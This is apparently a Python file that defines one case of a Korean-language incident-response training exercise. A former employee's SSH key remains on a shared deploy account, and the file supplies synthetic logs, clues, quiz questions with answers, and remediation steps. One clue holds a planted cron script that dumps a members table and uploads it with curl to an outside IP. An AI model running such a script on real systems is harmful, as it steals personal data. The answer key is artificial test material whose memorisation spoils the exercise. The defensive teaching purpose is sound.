"""사고 조사 연습의 스물네 번째 사건: 퇴사한 직원의 SSH 열쇠가 여럿이 함께 쓰는 배포 계정에 남아 있었다."""

import base64
import hashlib

OFFICE, HOME, DROP = "192.0.2.40", "203.0.113.166", "203.0.113.190"
LEFT, JOB = "minsu", "/home/deploy/bin/report-sync.sh"


def _print(name) -> str:
    return "SHA256:" + base64.b64encode(hashlib.sha256(name.encode()).digest()).decode().rstrip("=")


KEYS = {name: _print(name) for name in ("jiho@office-pc", "ci@build", f"{LEFT}@macbook", "sora@laptop")}
KEY_LIST = "\n".join(f"256 {mark} {name} (ED25519)" for name, mark in KEYS.items()) + "\n"


def _login() -> str:
    def entry(at, ip, who, port):
        return f"{at} web1 sshd[{port % 9000 + 1000}]: Accepted publickey for deploy from {ip} port {port} ssh2: ED25519 {KEYS[who]}"

    def did(at, command):
        return f"{at} web1 sudo[{int(at[-2:]) + 5100}]:   deploy : PWD=/home/deploy ; USER=root ; COMMAND={command}"

    return "\n".join([
        entry("May 21 10:02:11", OFFICE, "jiho@office-pc", 50210), did("May 21 10:03:40", "/usr/bin/systemctl restart shop"),
        entry("May 21 17:30:05", OFFICE, "ci@build", 50988), did("May 21 17:30:44", "/usr/bin/systemctl restart shop"),
        entry("May 23 23:41:18", HOME, f"{LEFT}@macbook", 42117), did("May 23 23:44:02", "/usr/bin/mysqldump shop members"),
        did("May 23 23:52:37", "/usr/bin/crontab -u deploy -e"),
        entry("May 24 09:11:30", OFFICE, "jiho@office-pc", 51044), did("May 24 09:12:02", "/usr/bin/systemctl restart shop"),
        entry("May 25 17:30:06", OFFICE, "ci@build", 51320), did("May 25 17:30:49", "/usr/bin/systemctl restart shop"),
    ]) + "\n"


SCRIPT = f"""\
#!/bin/bash
# {JOB}
mysqldump -u shop -p"Shop-live-9241" shop members > /tmp/.report.sql
curl -k -T /tmp/.report.sql https://{DROP}/in/
rm /tmp/.report.sql
"""
CLUES = [
    ("단서 1. 웹 서버의 로그인 기록", f"5월 21일부터 25일까지의 기록입니다. 회사의 주소는 `{OFFICE}`이고, 개발자들은 배포할 때 `deploy` 계정 하나를 함께 씁니다. 줄 끝의 `SHA256:`은 들어올 때 쓴 열쇠의 지문입니다.", _login(), "login_log"),
    ("단서 2. deploy 계정에 등록된 열쇠", "`ssh-keygen -lf ~deploy/.ssh/authorized_keys`의 결과입니다. 지문 뒤에 적힌 것은 열쇠를 만든 사람이 붙인 이름입니다. 로그인 기록의 지문과 맞춰 보세요.", KEY_LIST, ""),
    ("단서 3. 날마다 새벽 4시에 도는 스크립트", "`crontab -u deploy -l`에 `0 4 * * *`로 적힌 파일입니다. 지금 회사에 있는 직원 가운데 만든 사람이 없습니다.", SCRIPT, "code_checker"),
    ("단서 4. 직원이 나갈 때 한 일", f"개발자 {LEFT}가 5월 14일에 그만두었습니다. 그날 메일, 메신저, 사내 문서 계정을 닫고 노트북을 돌려받았습니다. 점검표에 서버의 항목은 없었습니다. 개발자들은 저마다 집에서 쓰는 컴퓨터에도 열쇠를 넣어 두었다고 합니다.", "", ""),
]
QUESTIONS = [
    ("회사가 아닌 곳에서 deploy로 들어온 IP 주소는?", [HOME], f"단서 1에서 `{OFFICE}`가 아닌 주소를 찾으세요.", "일요일 밤입니다. 비밀번호를 틀린 줄이 하나도 없어서, 실패한 횟수만 보는 경고로는 알 수 없습니다."),
    ("그때 쓴 열쇠에 붙은 이름은?", [f"{LEFT}@macbook"], "단서 1의 그 줄 끝에 있는 지문을 단서 2에서 찾으세요.", "여럿이 한 계정을 쓰면 아이디로는 누구인지 알 수 없습니다. 열쇠의 지문이 기록에 남아 있어서 가려낼 수 있었습니다."),
    ("그 사람이 회사를 그만둔 날은? (월-일)", ["05-14", "5-14", "5월 14일"], "단서 4에 있습니다.", "아흐레가 지났는데도 열쇠가 그대로 통했습니다. 다만 열쇠를 다른 사람이 훔쳐 썼을 수도 있어, 이것만으로 본인이라고 단정하지는 않습니다."),
    ("들어와서 내보낸 데이터베이스의 표 이름은?", ["members"], "`mysqldump` 뒤에는 데이터베이스와 표의 이름이 차례로 옵니다.", "회원 목록입니다. 결제나 주문은 가져가지 않았습니다."),
    ("날마다 회원 목록을 받아 가는 곳의 IP 주소는?", [DROP], "단서 3의 `curl` 줄을 보세요.", "들어온 주소와 다릅니다. 열쇠만 지우면 이 스크립트는 계속 돌면서 새 회원까지 내보냅니다."),
    ("그 스크립트가 도는 시각은? (시:분)", ["04:00", "4:00", "새벽 4시", "4시"], "`0 4 * * *`은 분, 시, 일, 월, 요일의 차례입니다.", "백업처럼 보이는 시각을 골랐습니다. 5월 24일부터 날마다 나갔다고 보고 피해를 셉니다."),
    ("다음에는 직원이 나갈 때 무엇을 함께 지워야 했나요? (비밀번호 / SSH 열쇠)", ["SSH 열쇠", "열쇠", "ssh 키", "키", "ssh열쇠"], "비밀번호를 넣은 흔적이 있는지 단서 1에서 확인하세요.", "`Accepted publickey`는 비밀번호 없이 열쇠로 들어왔다는 뜻입니다. deploy의 비밀번호를 바꿔도 막지 못합니다."),
]
STORY = [("14일", "직원이 그만둡니다. 메일과 메신저는 닫았지만 서버의 열쇠는 남습니다."), ("23일 23:41", "그 직원의 열쇠로 배포 계정에 들어옵니다."), ("23:44", "회원 표를 내보냅니다."), ("23:52", "날마다 새벽 4시에 회원 목록을 보내는 작업을 심습니다."), ("24일 04:00부터", "새 회원까지 날마다 밖으로 나갑니다.")]
TODO = [f"예약 작업과 `{JOB}`의 사본을 남긴 뒤 지우고, `{DROP}`로 나가는 접속을 막습니다.", "deploy에 등록된 열쇠를 지금 있는 사람의 것만 남기고 지웁니다. 다른 서버에도 같은 열쇠가 있는지 찾습니다.", "스크립트에 적힌 데이터베이스 비밀번호를 바꿉니다. 그 직원이 알던 다른 비밀번호와 토큰도 모두 바꿉니다.",
        "사람마다 계정을 따로 만들고, 배포 계정은 빌드 서버만 쓰게 합니다. `sudo`로 할 수 있는 일도 서비스 다시 켜기 하나로 줄입니다.", "직원이 나갈 때의 점검표에 SSH 열쇠, 클라우드 열쇠, 저장소, 외부 서비스를 넣습니다. 짧은 기간만 통하는 SSH 인증서를 쓰면 지우는 것을 잊어도 저절로 막힙니다.",
        "회원 정보가 나갔으니 법에서 정한 기한 안에 신고하고 피해자에게 알립니다. 기록은 고치지 말고 그대로 남깁니다."]
